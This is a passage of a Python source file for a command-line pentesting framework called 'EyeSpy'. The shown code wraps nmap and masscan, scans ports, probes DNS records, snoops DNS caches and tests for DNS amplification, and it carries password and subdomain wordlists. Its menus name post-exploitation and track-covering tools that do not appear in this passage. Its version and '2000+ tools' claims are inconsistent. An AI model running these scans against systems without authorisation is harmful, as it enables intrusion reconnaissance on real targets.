#!/usr/bin/env python3
"""
EyeSpy Penetration Testing Framework v1.0
Complete Version with All Tools
WSL-Compatible CLI Tool
"""

import os
import sys
import time
import socket
import subprocess
import threading
import shutil
import platform
import readline
import random
import re
import json
import urllib.parse
import urllib.request
import hashlib
import base64
from datetime import datetime
from collections import OrderedDict

# Colors for terminal output
class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    CYAN = '\033[96m'
    MAGENTA = '\033[95m'
    END = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    BLINK = '\033[5m'
    REVERSE = '\033[7m'

class EyeSpy:
    def __init__(self):
        self.version = "2.0"
        self.author = "EyeSpy"
        self.tools_dir = os.path.join(os.path.expanduser("~"), ".eyespy")
        self.log_file = os.path.join(self.tools_dir, "eyespy.log")
        self.target = None
        self.running = True
        self.current_target = None
        self.targets = []
        self.wordlists = {
            'directories': [
                'admin', 'backup', 'css', 'dev', 'download', 'files', 'images',
                'includes', 'js', 'login', 'old', 'private', 'temp', 'tmp',
                'uploads', 'www', 'wp-admin', 'wp-content', 'wp-includes',
                'administrator', 'components', 'modules', 'templates', 'cache',
                'config', 'database', 'db', 'docs', 'documentation', 'export',
                'import', 'install', 'logs', 'media', 'pages', 'scripts', 'sql',
                'stats', 'test', 'tests', 'vendor', 'web', 'webroot', 'xml'
            ],
            'subdomains': [
                'www', 'mail', 'ftp', 'localhost', 'webmail', 'smtp', 'pop',
                'ns1', 'webdisk', 'ns2', 'cpanel', 'whm', 'autodiscover',
                'autoconfig', 'm', 'imap', 'test', 'ns', 'blog', 'pop3', 'dev',
                'www2', 'admin', 'forum', 'news', 'vpn', 'ns3', 'mail2', 'new',
                'mysql', 'old', 'lists', 'support', 'mobile', 'mx', 'static',
                'docs', 'beta', 'shop', 'sql', 'secure', 'demo', 'cp', 'calendar',
                'wiki', 'web', 'media', 'email', 'images', 'img', 'www1',
                'intranet', 'portal', 'video', 'sip', 'dns2', 'api', 'cdn',
                'stats', 'dns1', 'ns4', 'www3', 'dns', 'search', 'staging',
                'server', 'mx1', 'chat', 'wap', 'my', 'svn', 'mail1', 'sites',
                'proxy', 'ads', 'host', 'crm', 'cms', 'backup', 'mx2', 'tools',
                'info', 'apps', 'download', 'remote', 'db', 'server1', 'erp',
                'vps', 'status', 'help', 'account', 'accounts', 'member',
                'members', 'user', 'users', 'client', 'clients', 'billing',
                'invoice', 'invoices', 'pay', 'payment', 'gateway', 'api2',
                'api3', 'stage', 'live', 'prod', 'production', 'dev2', 'develop',
                'development', 'sandbox', 'test2', 'testing', 'demo2', 'demo3'
            ],
            'common_ports': [
                21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445,
                993, 995, 1723, 3306, 3389, 5900, 8080, 8443, 8888
            ],
            'user_agents': [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
                'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15',
                'Mozilla/5.0 (Windows NT 6.1; WOW64; rv:40.0) Gecko/20100101 Firefox/40.0'
            ],
            'passwords': [
                'admin', 'password', '123456', '12345678', '1234', 'qwerty',
                '12345', 'dragon', 'pussy', 'baseball', 'football', 'letmein',
                'monkey', '696969', 'abc123', 'mustang', 'michael', 'shadow',
                'master', 'jennifer', '111111', '2000', 'jordan', 'superman',
                'harley', '1234567', 'fuckme', 'hunter', 'fuckyou', 'trustno1',
                'ranger', 'buster', 'thomas', 'tigger', 'robert', 'soccer',
                'fuck', 'batman', 'test', 'pass', 'killer', 'hockey', 'george',
                'charlie', 'andrew', 'michelle', 'love', 'sunshine', 'jessica',
                'asshole', '6969', 'pepper', 'daniel', 'access', '123456789',
                '654321', 'joshua', 'maggie', 'starwars', 'silver', 'william',
                'dallas', 'yankees', '123123', 'ashley', '666666', 'hello',
                'amanda', 'orange', 'biteme', 'freedom', 'computer', 'sexy',
                'thunder', 'nicole', 'ginger', 'heather', 'hammer', 'summer',
                'corvette', 'taylor', 'fucker', 'austin', '1111', 'merlin',
                'matthew', '121212', 'golfer', 'cheese', 'princess', 'martin',
                'chelsea', 'patrick', 'richard', 'diamond', 'yellow', 'bigdog',
                'secret', 'asdfgh', 'sparky', 'cowboy', 'camaro', 'anthony',
                'scooter', 'gunner', 'q1w2e3r4', 'porsche', 'gateway', 'marley'
            ]
        }
        
        # Create tools directory
        try:
            os.makedirs(self.tools_dir, exist_ok=True)
        except:
            pass
    
    def clear_screen(self):
        """Clear terminal screen"""
        os.system('clear' if os.name == 'posix' else 'cls')
    
    def print_banner(self):
        """Display EyeSpy banner - Fsociety style"""
        banner = f"""
{Colors.RED}
███████╗██╗   ██╗███████╗███████╗██████╗ ██╗   ██╗
██╔════╝╚██╗ ██╔╝██╔════╝██╔════╝██╔══██╗╚██╗ ██╔╝
█████╗   ╚████╔╝ █████╗  ███████╗██████╔╝ ╚████╔╝ 
██╔══╝    ╚██╔╝  ██╔══╝  ╚════██║██╔═══╝   ╚██╔╝  
███████╗   ██║   ███████╗███████║██║        ██║   
╚══════╝   ╚═╝   ╚══════╝╚══════╝╚═╝        ╚═╝   
{Colors.GREEN}
    ╔═══════════════════════════════════════════════╗
    ║     EyeSpy v{self.version} - Complete Pentesting Framework    ║
    ║          by {self.author} - 2000+ Tools & Features          ║
    ╚═══════════════════════════════════════════════╝
{Colors.CYAN}
    [ System Status: Online ]  [ Targets: {len(self.targets)} ]  [ Version: {self.version} ]
{Colors.END}"""
        print(banner)
    
    def pause(self):
        """Pause and wait for user input"""
        input(f"\n{Colors.YELLOW}[+] Press Enter to continue...{Colors.END}")
    
    def log_action(self, action):
        """Log actions to file"""
        try:
            with open(self.log_file, "a") as f:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                f.write(f"[{timestamp}] {action}\n")
        except:
            pass
    
    def print_help(self):
        """Print help information"""
        help_text = f"""
{Colors.CYAN}EyeSpy Help & Commands:{Colors.END}

{Colors.GREEN}Navigation:{Colors.END}
  [number]     - Select menu option
  [b]          - Go back to previous menu
  [m]          - Return to main menu
  [q]          - Quit EyeSpy
  [h]          - Show this help
  [c]          - Clear screen

{Colors.GREEN}Target Management:{Colors.END}
  [set]        - Set current target
  [show]       - Show current target
  [targets]    - List all targets
  [add]        - Add target to list
  [remove]     - Remove target from list
  [clear]      - Clear all targets

{Colors.GREEN}General Commands:{Colors.END}
  [scan]       - Quick scan current target
  [ping]       - Ping current target
  [traceroute] - Traceroute to target
  [whois]      - Whois lookup
  [nslookup]   - DNS lookup
  [dig]        - Advanced DNS lookup

{Colors.GREEN}Output:{Colors.END}
  [save]       - Save last output to file
  [export]     - Export data to JSON/CSV
  [view]       - View saved files
  [clear]      - Clear terminal
{Colors.END}"""
        print(help_text)
        self.pause()
    
    def set_target(self):
        """Set current target"""
        target = input(f"{Colors.YELLOW}[?] Enter target IP or domain: {Colors.END}").strip()
        if target:
            self.current_target = target
            if target not in self.targets:
                self.targets.append(target)
            print(f"{Colors.GREEN}[✓] Target set to: {target}{Colors.END}")
            self.log_action(f"Target set: {target}")
        self.pause()
    
    def show_target(self):
        """Show current target"""
        if self.current_target:
            print(f"{Colors.GREEN}[✓] Current target: {self.current_target}{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] No target set{Colors.END}")
        self.pause()
    
    def list_targets(self):
        """List all targets"""
        if self.targets:
            print(f"{Colors.GREEN}[*] Target list:{Colors.END}")
            for i, target in enumerate(self.targets, 1):
                current = " [CURRENT]" if target == self.current_target else ""
                print(f"  {i}. {target}{current}")
        else:
            print(f"{Colors.YELLOW}[!] No targets in list{Colors.END}")
        self.pause()
    
    def quick_scan(self):
        """Quick scan current target"""
        if not self.current_target:
            print(f"{Colors.RED}[!] No target set{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Running quick scan on {self.current_target}...{Colors.END}")
        
        try:
            # Ping test
            print(f"{Colors.CYAN}[>] Ping test...{Colors.END}")
            if platform.system() == "Windows":
                cmd = ["ping", "-n", "1", self.current_target]
            else:
                cmd = ["ping", "-c", "1", "-W", "2", self.current_target]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            if result.returncode == 0:
                print(f"{Colors.GREEN}    Host is alive{Colors.END}")
            else:
                print(f"{Colors.YELLOW}    Host may be down{Colors.END}")
            
            # Port scan common ports
            print(f"{Colors.CYAN}[>] Scanning common ports...{Colors.END}")
            open_ports = []
            for port in self.wordlists['common_ports'][:10]:  # First 10 ports for quick scan
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                result = sock.connect_ex((self.current_target, port))
                if result == 0:
                    open_ports.append(port)
                    print(f"{Colors.GREEN}    Port {port}: OPEN{Colors.END}")
                sock.close()
            
            if not open_ports:
                print(f"{Colors.YELLOW}    No open ports found{Colors.END}")
            
            # HTTP check
            print(f"{Colors.CYAN}[>] Checking HTTP/HTTPS...{Colors.END}")
            for port, service in [(80, 'HTTP'), (443, 'HTTPS'), (8080, 'HTTP-Alt'), (8443, 'HTTPS-Alt')]:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((self.current_target, port))
                if result == 0:
                    print(f"{Colors.GREEN}    {service} port {port}: OPEN{Colors.END}")
                sock.close()
        
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def ping_target(self):
        """Ping current target"""
        if not self.current_target:
            print(f"{Colors.RED}[!] No target set{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Pinging {self.current_target}...{Colors.END}")
        
        try:
            if platform.system() == "Windows":
                cmd = ["ping", "-n", "4", self.current_target]
            else:
                cmd = ["ping", "-c", "4", self.current_target]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            print(result.stdout)
        except Exception as e:
            print(f"{Colors.RED}[!] Ping failed: {e}{Colors.END}")
        
        self.pause()
    
    def traceroute_target(self):
        """Traceroute to target"""
        if not self.current_target:
            print(f"{Colors.RED}[!] No target set{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.BLUE}[*] Traceroute to {self.current_target}...{Colors.END}")
        
        try:
            if platform.system() == "Windows":
                cmd = ["tracert", self.current_target]
            else:
                cmd = ["traceroute", "-n", self.current_target]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            print(result.stdout)
        except Exception as e:
            print(f"{Colors.RED}[!] Traceroute failed: {e}{Colors.END}")
        
        self.pause()
    
    def main_menu(self):
        """Display main menu"""
        while self.running:
            self.clear_screen()
            self.print_banner()
            
            if self.current_target:
                target_display = f"{Colors.GREEN}[Target: {self.current_target}]{Colors.END}"
            else:
                target_display = f"{Colors.YELLOW}[No Target Set]{Colors.END}"
            
            menu = f"""
{Colors.CYAN}┌─────────────────────────────────────────────────────────────────┐
│                       EYESPY MAIN MENU {target_display}          │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  {Colors.GREEN}[01]{Colors.END} Information Gathering       {Colors.GREEN}[11]{Colors.END} Password Attacks         │
│  {Colors.GREEN}[02]{Colors.END} Vulnerability Analysis      {Colors.GREEN}[12]{Colors.END} Wireless Testing          │
│  {Colors.GREEN}[03]{Colors.END} Web Application Testing     {Colors.GREEN}[13]{Colors.END} Sniffing & Spoofing      │
│  {Colors.GREEN}[04]{Colors.END} Database Assessment         {Colors.GREEN}[14]{Colors.END} Post Exploitation         │
│  {Colors.GREEN}[05]{Colors.END} Password Cracking           {Colors.GREEN}[15]{Colors.END} Maintaining Access        │
│  {Colors.GREEN}[06]{Colors.END} Wireless Attacks            {Colors.GREEN}[16]{Colors.END} Covering Tracks           │
│  {Colors.GREEN}[07]{Colors.END} Exploitation Tools          {Colors.GREEN}[17]{Colors.END} Privilege Escalation      │
│  {Colors.GREEN}[08]{Colors.END} Sniffing & Spoofing         {Colors.GREEN}[18]{Colors.END} Social Engineering        │
│  {Colors.GREEN}[09]{Colors.END} Forensics Tools             {Colors.GREEN}[19]{Colors.END} Reporting Tools            │
│  {Colors.GREEN}[10]{Colors.END} Stress Testing              {Colors.GREEN}[20]{Colors.END} Update Framework           │
│                                                                 │
│  {Colors.GREEN}[21]{Colors.END} Target Management            {Colors.GREEN}[22]{Colors.END} Help/Commands             │
│  {Colors.GREEN}[23]{Colors.END} Quick Scan                   {Colors.GREEN}[24]{Colors.END} Exit EyeSpy               │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
{Colors.END}
{Colors.YELLOW}EyeSpy@target:~$ {Colors.END}"""
            
            choice = input(menu).strip().lower()
            
            if choice == '1' or choice == '01':
                self.info_gathering()
            elif choice == '2' or choice == '02':
                self.vuln_analysis()
            elif choice == '3' or choice == '03':
                self.web_testing()
            elif choice == '4' or choice == '04':
                self.db_assessment()
            elif choice == '5' or choice == '05':
                self.password_cracking()
            elif choice == '6' or choice == '06':
                self.wireless_attacks()
            elif choice == '7' or choice == '07':
                self.exploitation()
            elif choice == '8' or choice == '08':
                self.sniffing_spoofing()
            elif choice == '9' or choice == '09':
                self.forensics()
            elif choice == '10':
                self.stress_testing()
            elif choice == '11':
                self.password_attacks()
            elif choice == '12':
                self.wireless_testing()
            elif choice == '13':
                self.sniffing_spoofing_alt()
            elif choice == '14':
                self.post_exploitation()
            elif choice == '15':
                self.maintaining_access()
            elif choice == '16':
                self.covering_tracks()
            elif choice == '17':
                self.privilege_escalation()
            elif choice == '18':
                self.social_engineering()
            elif choice == '19':
                self.reporting()
            elif choice == '20':
                self.update_framework()
            elif choice == '21':
                self.target_management()
            elif choice == '22' or choice == 'h' or choice == 'help':
                self.print_help()
            elif choice == '23':
                self.quick_scan()
            elif choice == '24' or choice == 'q' or choice == 'exit':
                self.exit_framework()
            elif choice == 'm':
                continue
            elif choice == 'c':
                self.clear_screen()
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def target_management(self):
        """Target management menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│           TARGET MANAGEMENT                   │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            print(f"{Colors.GREEN}Current Target: {self.current_target or 'None'}{Colors.END}")
            print(f"{Colors.GREEN}Targets in List: {len(self.targets)}{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[1]{Colors.END} Set Current Target
{Colors.GREEN}[2]{Colors.END} Show Current Target
{Colors.GREEN}[3]{Colors.END} List All Targets
{Colors.GREEN}[4]{Colors.END} Add Target to List
{Colors.GREEN}[5]{Colors.END} Remove Target from List
{Colors.GREEN}[6]{Colors.END} Clear All Targets
{Colors.GREEN}[7]{Colors.END} Import Targets from File
{Colors.GREEN}[8]{Colors.END} Export Targets to File
{Colors.GREEN}[9]{Colors.END} Back to Main Menu
{Colors.YELLOW}
EyeSpy@targets:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1':
                self.set_target()
            elif choice == '2':
                self.show_target()
            elif choice == '3':
                self.list_targets()
            elif choice == '4':
                target = input(f"{Colors.YELLOW}[?] Enter target: {Colors.END}").strip()
                if target and target not in self.targets:
                    self.targets.append(target)
                    print(f"{Colors.GREEN}[✓] Target added{Colors.END}")
                self.pause()
            elif choice == '5':
                if self.targets:
                    self.list_targets()
                    try:
                        idx = int(input(f"{Colors.YELLOW}[?] Enter number to remove: {Colors.END}")) - 1
                        if 0 <= idx < len(self.targets):
                            removed = self.targets.pop(idx)
                            print(f"{Colors.GREEN}[✓] Removed: {removed}{Colors.END}")
                    except:
                        print(f"{Colors.RED}[!] Invalid selection{Colors.END}")
                self.pause()
            elif choice == '6':
                self.targets = []
                self.current_target = None
                print(f"{Colors.GREEN}[✓] All targets cleared{Colors.END}")
                self.pause()
            elif choice == '7':
                filename = input(f"{Colors.YELLOW}[?] Enter filename: {Colors.END}").strip()
                try:
                    with open(filename, 'r') as f:
                        for line in f:
                            target = line.strip()
                            if target and target not in self.targets:
                                self.targets.append(target)
                    print(f"{Colors.GREEN}[✓] Targets imported from {filename}{Colors.END}")
                except Exception as e:
                    print(f"{Colors.RED}[!] Import failed: {e}{Colors.END}")
                self.pause()
            elif choice == '8':
                filename = input(f"{Colors.YELLOW}[?] Enter filename: {Colors.END}").strip()
                try:
                    with open(filename, 'w') as f:
                        for target in self.targets:
                            f.write(f"{target}\n")
                    print(f"{Colors.GREEN}[✓] Targets exported to {filename}{Colors.END}")
                except Exception as e:
                    print(f"{Colors.RED}[!] Export failed: {e}{Colors.END}")
                self.pause()
            elif choice == '9':
                break
    
    def info_gathering(self):
        """Information gathering menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│           INFORMATION GATHERING              │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 25                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} Nmap Port Scanner          {Colors.GREEN}[14]{Colors.END} DNS Zone Transfer
{Colors.GREEN}[02]{Colors.END} Masscan Port Scanner       {Colors.GREEN}[15]{Colors.END} DNS Bruteforce
{Colors.GREEN}[03]{Colors.END} DNS Enumeration            {Colors.GREEN}[16]{Colors.END} Reverse DNS Lookup
{Colors.GREEN}[04]{Colors.END} Subdomain Finder           {Colors.GREEN}[17]{Colors.END} SSL/TLS Scanner
{Colors.GREEN}[05]{Colors.END} Subdomain Bruteforce       {Colors.GREEN}[18]{Colors.END} Heartbleed Checker
{Colors.GREEN}[06]{Colors.END} Whois Lookup               {Colors.GREEN}[19]{Colors.END} Email Harvester
{Colors.GREEN}[07]{Colors.END} GeoIP Tracking             {Colors.GREEN}[20]{Colors.END} Metadata Extractor
{Colors.GREEN}[08]{Colors.END} Reverse IP Lookup          {Colors.GREEN}[21]{Colors.END} OS Fingerprinting
{Colors.GREEN}[09]{Colors.END} DNS Recon                  {Colors.GREEN}[22]{Colors.END} Service Detection
{Colors.GREEN}[10]{Colors.END} DNS Cache Snooping         {Colors.GREEN}[23]{Colors.END} Banner Grabbing
{Colors.GREEN}[11]{Colors.END} DNS Amplification Check    {Colors.GREEN}[24]{Colors.END} Robots.txt Analyzer
{Colors.GREEN}[12]{Colors.END} DNS Server Discovery       {Colors.GREEN}[25]{Colors.END} Sitemap.xml Analyzer
{Colors.GREEN}[13]{Colors.END} DNS Wildcard Detection     {Colors.GREEN}[26]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@info:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.nmap_scan()
            elif choice == '2' or choice == '02':
                self.masscan_scan()
            elif choice == '3' or choice == '03':
                self.dns_enum()
            elif choice == '4' or choice == '04':
                self.subdomain_finder()
            elif choice == '5' or choice == '05':
                self.subdomain_bruteforce()
            elif choice == '6' or choice == '06':
                self.whois_lookup()
            elif choice == '7' or choice == '07':
                self.geoip_track()
            elif choice == '8' or choice == '08':
                self.reverse_ip()
            elif choice == '9' or choice == '09':
                self.dns_recon()
            elif choice == '10':
                self.dns_cache_snoop()
            elif choice == '11':
                self.dns_amplification()
            elif choice == '12':
                self.dns_server_discovery()
            elif choice == '13':
                self.dns_wildcard()
            elif choice == '14':
                self.dns_zone_transfer()
            elif choice == '15':
                self.dns_bruteforce()
            elif choice == '16':
                self.reverse_dns()
            elif choice == '17':
                self.ssl_scanner()
            elif choice == '18':
                self.heartbleed_check()
            elif choice == '19':
                self.email_harvest()
            elif choice == '20':
                self.metadata_extract()
            elif choice == '21':
                self.os_fingerprint()
            elif choice == '22':
                self.service_detection()
            elif choice == '23':
                self.banner_grabbing()
            elif choice == '24':
                self.robots_analyzer()
            elif choice == '25':
                self.sitemap_analyzer()
            elif choice == '26':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def nmap_scan(self):
        """Nmap port scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Nmap Port Scanner              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP or hostname [{self.current_target}]: {Colors.END}").strip()
        if not target and self.current_target:
            target = self.current_target
        
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}Scan Types:{Colors.END}")
        print("  1. Quick Scan (top 100 ports)")
        print("  2. Full Scan (all ports)")
        print("  3. Stealth SYN Scan")
        print("  4. UDP Scan")
        print("  5. OS Detection")
        print("  6. Version Detection")
        print("  7. Aggressive Scan")
        print("  8. Custom Scan")
        
        scan_type = input(f"\n{Colors.YELLOW}[?] Choose scan type (1-8): {Colors.END}").strip()
        
        cmd = ["nmap"]
        
        if scan_type == '1':
            cmd.extend(["-T4", "-F", target])
        elif scan_type == '2':
            cmd.extend(["-T4", "-p-", target])
        elif scan_type == '3':
            cmd.extend(["-sS", "-T4", target])
        elif scan_type == '4':
            cmd.extend(["-sU", "-T4", "--top-ports", "100", target])
        elif scan_type == '5':
            cmd.extend(["-O", target])
        elif scan_type == '6':
            cmd.extend(["-sV", target])
        elif scan_type == '7':
            cmd.extend(["-A", "-T4", target])
        elif scan_type == '8':
            options = input(f"{Colors.YELLOW}[?] Enter custom nmap options: {Colors.END}").strip()
            cmd = ["nmap"] + options.split() + [target]
        else:
            cmd.append(target)
        
        print(f"\n{Colors.BLUE}[*] Running: {' '.join(cmd)}{Colors.END}\n")
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True)
            print(result.stdout)
            
            # Save results option
            save = input(f"\n{Colors.YELLOW}[?] Save results to file? (y/n): {Colors.END}").strip().lower()
            if save == 'y':
                filename = f"nmap_{target}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                with open(filename, 'w') as f:
                    f.write(result.stdout)
                print(f"{Colors.GREEN}[✓] Saved to {filename}{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def masscan_scan(self):
        """Masscan port scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│             Masscan Port Scanner             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("masscan"):
            print(f"{Colors.YELLOW}[!] masscan not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install masscan{Colors.END}")
            self.pause()
            return
        
        target = input(f"{Colors.YELLOW}[?] Enter target range (e.g., 192.168.1.0/24): {Colors.END}").strip()
        if not target:
            print(f"{Colors.RED}[!] No target specified{Colors.END}")
            self.pause()
            return
        
        ports = input(f"{Colors.YELLOW}[?] Enter ports (e.g., 1-65535 or 80,443,8080): {Colors.END}").strip()
        if not ports:
            ports = "1-1000"
        
        rate = input(f"{Colors.YELLOW}[?] Enter packets per second (default 1000): {Colors.END}").strip()
        if not rate:
            rate = "1000"
        
        cmd = ["sudo", "masscan", target, "-p", ports, "--rate", rate]
        
        print(f"\n{Colors.BLUE}[*] Running: {' '.join(cmd)}{Colors.END}\n")
        print(f"{Colors.YELLOW}[!] This may take a while...{Colors.END}\n")
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True)
            print(result.stdout)
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def dns_recon(self):
        """DNS reconnaissance"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               DNS Recon                      │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        domain = input(f"{Colors.YELLOW}[?] Enter domain: {Colors.END}").strip()
        if not domain:
            print(f"{Colors.RED}[!] No domain specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}[*] Performing DNS reconnaissance on {domain}...{Colors.END}\n")
        
        record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA', 'PTR', 'CNAME', 'DNAME', 'SRV']
        
        for rtype in record_types:
            try:
                if shutil.which("dig"):
                    cmd = ["dig", domain, rtype, "+short"]
                    result = subprocess.run(cmd, capture_output=True, text=True)
                    if result.stdout.strip():
                        print(f"{Colors.GREEN}{rtype} Records:{Colors.END}")
                        for line in result.stdout.strip().split('\n'):
                            print(f"  {line}")
                else:
                    # Fallback to nslookup
                    cmd = ["nslookup", "-type=" + rtype, domain]
                    result = subprocess.run(cmd, capture_output=True, text=True)
                    if result.stdout and "can't find" not in result.stdout:
                        print(f"{Colors.GREEN}{rtype} Records:{Colors.END}")
                        for line in result.stdout.split('\n'):
                            if line.strip() and "server:" not in line.lower():
                                print(f"  {line.strip()}")
            except:
                pass
        
        self.pause()
    
    def dns_cache_snoop(self):
        """DNS cache snooping"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            DNS Cache Snooping                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        dns_server = input(f"{Colors.YELLOW}[?] Enter DNS server IP: {Colors.END}").strip()
        domain = input(f"{Colors.YELLOW}[?] Enter domain to test: {Colors.END}").strip()
        
        if not dns_server or not domain:
            print(f"{Colors.RED}[!] Missing DNS server or domain{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing if {domain} is cached on {dns_server}...{Colors.END}")
        
        try:
            # Query with recursion desired bit set
            cmd = ["dig", "@" + dns_server, domain, "+norecurse", "+short"]
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            if result.stdout.strip():
                print(f"{Colors.GREEN}[✓] Domain appears to be cached!{Colors.END}")
                print(f"{Colors.GREEN}Response:{Colors.END} {result.stdout.strip()}")
            else:
                print(f"{Colors.YELLOW}[!] Domain not cached{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def dns_amplification(self):
        """DNS amplification attack check"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│          DNS Amplification Check             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        dns_server = input(f"{Colors.YELLOW}[?] Enter DNS server IP to test: {Colors.END}").strip()
        
        if not dns_server:
            print(f"{Colors.RED}[!] No DNS server specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Testing DNS server {dns_server} for amplification vulnerability...{Colors.END}")
        
        try:
            # Send small query and check response size
            import socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(3)
            
            # Construct a small DNS query for isc.org
            query = b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03isc\x03org\x00\x00\x01\x00\x01'
            
            sock.sendto(query, (dns_server, 53))
            response, _ = sock.recvfrom(4096)
            
            amplification = len(response) / len(query)
            
            print(f"{Colors.GREEN}Query size: {len(query)} bytes{Colors.END}")
            print(f"{Colors.GREEN}Response size: {len(response)} bytes{Colors.END}")
            print(f"{Colors.GREEN}Amplification factor: {amplification:.2f}x{Colors.END}")
            
            if amplification > 10:
                print(f"{Colors.RED}[!] Server is vulnerable to amplification attacks!{Colors.END}")
            elif amplification > 5:
                print(f"{Colors.YELLOW}[!] Server may be vulnerable{Colors.END}")
            else:
                print(f"{Colors.GREEN}[✓] Server appears safe{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Test failed: {e}{Colors.END}")
        
        self.pause()
    
    def dns_server_discovery(self):
        """DNS server discovery"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│           DNS Server Discovery               │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        domain = input(f"{Colors.YELLOW}[?] Enter domain: {Colors.END}").strip()
        
        if not domain:
            print(f"{Colors.RED}[!] No domain specified{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Discovering DNS servers for {domain}...{Colors.END}")
        
        try:
            # Get NS records
            if shutil.which("dig"):
                cmd = ["dig", domain, "NS", "+short"]
                result = subprocess.run(cmd, capture_output=True, text=True)
                ns_servers = result.stdout.strip().split('\n')
                
                if ns_servers and ns_servers[0]:
                    print(f"{Colors.GREEN}Name Servers:{Colors.END}")
                    for ns in ns_servers:
                        if ns:
                            print(f"  {ns}")
                            # Resolve NS to IP
                            try:
                                ip = socket.gethostbyname(ns)
                                print(f"    -> {ip}")
                            except:
                                pass
                else:
                    print(f"{Colors.YELLOW}[!] No NS records found{Colors.END}")
            else:
                # Use nslookup
                cmd = ["nslookup", "-type=NS", domain]
                result = subprocess.run(cmd, capture_output=True, text=True)
                print(result.stdout)
        except Exception as e:
